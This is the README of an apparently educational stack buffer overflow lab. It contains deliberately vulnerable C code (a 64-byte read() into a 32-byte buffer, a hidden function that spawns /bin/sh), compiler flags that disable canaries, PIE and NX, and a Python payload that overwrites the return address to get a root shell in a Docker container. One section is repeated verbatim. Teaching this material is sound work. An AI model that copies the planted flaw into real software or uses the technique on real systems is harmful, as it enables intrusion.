# Buffer Overflow Exploit Demo

This project demonstrates a classic **stack-based buffer overflow** exploit that overwrites the return address on the stack to redirect program execution to a hidden function.

## ⚠️ Educational Purpose Only

This demonstration is for **educational purposes only** to understand:
- How buffer overflows work
- Why input validation is critical
- The importance of modern security protections

**DO NOT use this knowledge for malicious purposes.**

## 📋 Overview

The exploit takes advantage of a vulnerable C program (`overflow.c`) that:
1. Allocates a small 32-byte buffer on the stack
2. Unsafely reads 64 bytes of input into this buffer
3. Contains a hidden `debug_function()` that spawns a shell

By carefully crafting input that exceeds the buffer size, we can overwrite the return address and hijack program control flow.

## 🎯 The Vulnerability

### Vulnerable Code

```c
void debug_function() {
    printf("Enter debug function\n");
    fflush(stdout);  // Ensure message is visible before shell
    system("/bin/sh");  // Spawns a shell!
}

int bad_code() {
    char small_buffer[32] = {0};  // Only 32 bytes allocated
    int n = read(0, small_buffer, 64);  // BUT reads up to 64 bytes!
    printf("Read %d bytes into buffer of size %d\n", n, 32);
    return n;
}
```

**The Problem:** The `read()` call reads up to 64 bytes into a 32-byte buffer, causing a buffer overflow.

## 🔧 How The Exploit Works

### Stack Layout

When `bad_code()` is called, the stack looks like this (on 32-bit x86):

```
Higher addresses
+------------------+
| Return address   | ← We want to overwrite this!
+------------------+
| Saved EBP        | (8 bytes)
+------------------+
| Local variables  | (4 bytes)
+------------------+
| small_buffer[32] | (32 bytes)
+------------------+
Lower addresses
```

### Payload Structure

The exploit sends exactly **52 bytes** to overwrite the return address:

```
32 bytes 'A' → Fill the buffer
8 bytes  'B' → Overwrite saved EBP
4 bytes  'C' → Padding
4 bytes  'D' → Padding
4 bytes      → debug_function address (little-endian)
```

**Total: 52 bytes** of carefully crafted input.

### Execution Flow

1. **Normal execution**: `main()` → `bad_code()` → return to `main()`
2. **After overflow**: `main()` → `bad_code()` → return to `debug_function()` → shell!

## 🚀 Running the Exploit

### Prerequisites

- Docker installed and running
- Python 3 available
- Bash shell

### Execute

```bash
chmod +x exploit.sh
./exploit.sh
```

### What Happens

1. **Builds Docker image** with vulnerable code and 32-bit gcc
2. **Creates a persistent container** to avoid recompilation on each run
3. **Compiles the binary once** inside the container
4. **Finds the address** of `debug_function()` using `objdump`
5. **Generates and sends payload** to gain shell access as root

### Expected Output

```
[1/5] Building Docker image...
[2/5] Creating container...
[3/5] Compiling vulnerable binary...
[4/5] Locating debug_function address...
    debug_function @ 0x080491b6
[5/5] Running exploit...
Read 52 bytes into buffer of size 32
Enter debug function
whoami
root
```

You now have a root shell inside the container!

## ⚡ Efficiency Improvements

The exploit script includes several optimizations:

### Container Reuse
- Creates a **single persistent container** using `docker run -d` with `sleep infinity`
- Uses `docker exec` to run commands in the same container
- Automatic cleanup with `trap` on script exit
- Avoids creating multiple containers with `--rm`

### Single Compilation
- Binary is compiled **only once** in the container
- Same binary is used for both:
  - Address extraction with `objdump`
  - Exploit execution
- Eliminates redundant compilation steps

### Output Visibility
- `fflush(stdout)` ensures debug messages appear before shell takeover
- Prevents buffering issues that could hide exploit success indicators

## 🛡️ Security Protections (Deliberately Disabled)

Modern systems have multiple protections against buffer overflows. This demo **disables** them for educational purposes:

### Disabled Protections

| Protection | Flag | Purpose |
|------------|------|---------|
| **Stack Canaries** | `-fno-stack-protector` | Detects stack corruption |
| **ASLR** | `-no-pie -fno-pic` | Randomizes memory addresses |
| **DEP/NX** | `-z execstack` | Marks stack as executable |

### In Real Systems

With protections enabled:
- **Stack canaries** would detect the overflow and terminate the program
- **ASLR** would randomize addresses, making the exploit unreliable
- **DEP** would prevent execution of injected code on the stack

## 📚 Key Concepts

### 1. Buffer Overflow
Writing more data to a buffer than it can hold, corrupting adjacent memory.

### 2. Return Address Overwrite
Hijacking control flow by replacing the saved return address on the stack.

### 3. Little-Endian Encoding
On x86, addresses are stored in little-endian format (least significant byte first).

### 4. Stack Growth Direction
On x86, the stack grows downward (toward lower addresses), but arrays fill upward.

## ⚡ Efficiency Improvements

The exploit script includes several optimizations:

### Container Reuse
- Creates a **single persistent container** using `docker run -d` with `sleep infinity`
- Uses `docker exec` to run commands in the same container
- Automatic cleanup with `trap` on script exit
- Avoids creating multiple containers with `--rm`

### Single Compilation
- Binary is compiled **only once** in the container
- Same binary is used for both:
  - Address extraction with `objdump`
  - Exploit execution
- Eliminates redundant compilation steps

### Output Visibility
- `fflush(stdout)` ensures debug messages appear before shell takeover
- Prevents buffering issues that could hide exploit success indicators

## 🔍 Technical Details

### Compilation Flags

```bash
gcc -o overflow overflow.c -m32 \
    -fno-stack-protector \  # Disable stack canaries
    -no-pie \               # Disable PIE
    -fno-pic \              # Disable PIC
    -z execstack            # Allow executable stack
```

### Payload Generation

```python
import struct
payload = (
    b'A' * 32 +              # Fill buffer
    b'BBBBBBBB' +            # Overwrite saved EBP
    b'CCCC' +                # Padding
    b'DDDD' +                # Padding
    struct.pack('<I', addr)  # Return address (little-endian)
)
```

## 📁 Project Structure

```
.
├── Dockerfile       # Container with vulnerable environment
├── overflow.c       # Vulnerable C program
├── exploit.sh       # Automated exploit script
└── README.md        # This file
```

## 🎓 Learning Outcomes

After studying this demo, you should understand:

1. ✅ How stack-based buffer overflows work
2. ✅ Why bounds checking is essential
3. ✅ How return addresses can be hijacked
4. ✅ The importance of modern security protections
5. ✅ Why legacy systems are vulnerable
6. ✅ How to responsibly disclose security issues

## 🔐 Defense Mechanisms

To protect against buffer overflows:

### For Developers
- ✅ Use safe functions (`fgets`, `snprintf`, `strncpy`)
- ✅ Validate all input lengths
- ✅ Enable compiler protections
- ✅ Use memory-safe languages (Rust, Go)
- ✅ Conduct code reviews and security audits

### For Systems
- ✅ Enable ASLR (Address Space Layout Randomization)
- ✅ Use DEP/NX (Data Execution Prevention)
- ✅ Keep systems updated
- ✅ Use modern compilers with security features

## 🧹 Cleanup

The exploit script automatically cleans up the container on exit. To manually remove Docker artifacts:

```bash
# Remove the named container (if script was interrupted)
docker rm -f overflow-container

# Remove image
docker rmi buffer-overflow-test
```

## ⚖️ Legal Notice

This code is provided for **educational purposes only**. Unauthorized access to computer systems is illegal. Always obtain permission before testing security vulnerabilities.

## 📖 Further Reading

- [Smashing The Stack For Fun And Profit](http://phrack.org/issues/49/14.html) - Classic Phrack article
- [OWASP Buffer Overflow](https://owasp.org/www-community/vulnerabilities/Buffer_Overflow)
- [Modern Binary Exploitation](https://github.com/RPISEC/MBE)

---

**Remember:** With great knowledge comes great responsibility. Use this knowledge ethically and legally.
